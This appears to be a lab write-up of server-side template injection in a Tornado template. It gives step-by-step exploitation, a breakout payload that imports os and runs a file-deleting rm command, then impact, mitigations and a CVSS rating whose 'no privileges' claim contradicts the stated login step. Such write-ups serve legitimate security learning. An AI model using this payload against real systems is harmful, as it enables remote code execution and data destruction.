# Title: Server-Side Template Injection (SSTI) in a Code Context Leading to RCE

## Description
The application is vulnerable to Server-Side Template Injection in a *code context*. The "preferred name" / blog comment display preference is rendered through a Tornado (Python) template, where the user-controlled value is placed **inside** an existing template expression (e.g., `{{ <user input> }}`).

Because the input is injected into template code rather than plain text, an attacker must first break out of the existing expression and then inject their own statements. This allows execution of arbitrary Python, leading to Remote Code Execution.

## Steps to Exploit
1. Log in and navigate to account preferences; set/observe the "preferred name" feature controlled by the `blog-post-author-display` parameter (value such as `user.name`).
2. Intercept the request that sets this preference.
3. Confirm the injection point is a code context (the value sits inside `{{ ... }}`).
4. Break out of the existing expression, import `os`, and execute a system command.
5. Trigger rendering (post/view a comment) so the payload executes.

## Proof of Concept

**Original (benign) value:**
```
blog-post-author-display=user.name
```

**Detection — break out and evaluate:**
```
blog-post-author-display=user.name}}{{7*7}}
```
Output contains `49`, confirming code-context SSTI in Tornado.

**Exploitation Payload:**
```
blog-post-author-display=user.name}}{%25+import+os+%25}{{os.system('rm+/home/carlos/morale.txt')
```

Decoded:
```
user.name}}{% import os %}{{os.system('rm /home/carlos/morale.txt')
```

The `}}` closes the original expression, `{% import os %}` imports the module, and `{{os.system(...)}}` runs the command, deleting `/home/carlos/morale.txt` and confirming RCE.

![4201](images/4201.png)
![4202](images/4202.png)
![4203](images/4203.png)
![4204](images/4204.png)
![4205](images/4205.png)

## Impact
- Remote Code Execution on the application server.
- Full filesystem read/write and environment access.
- Disclosure of secrets, source code, and credentials.
- Lateral movement and full host/infrastructure compromise.
- Complete loss of confidentiality, integrity, and availability.

## Mitigation / Remediation
1. Never place user input inside template code/expressions.
2. Use logic-less templates or pass user data strictly as bound variables.
3. Sandbox the template rendering environment.
4. Apply strict input validation and contextual encoding.
5. Run the application with least privilege.

## CVSS Score
**CVSS v3.1 Score: 9.8 (Critical)**
**Vector:** `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H`

### CVSS Justification
- **Attack Vector: Network** — Exploitable remotely via an HTTP request.
- **Attack Complexity: Low** — A single breakout payload achieves execution.
- **Privileges Required: None** — Only an ordinary (self-registered) account is needed; the impact is full host compromise.
- **User Interaction: None** — Payload executes server-side on render.
- **Scope: Unchanged** — Execution within the application host context.
- **Confidentiality Impact: High** — Arbitrary file/secret disclosure.
- **Integrity Impact: High** — Arbitrary file modification/deletion.
- **Availability Impact: High** — Host disruption/destruction possible.
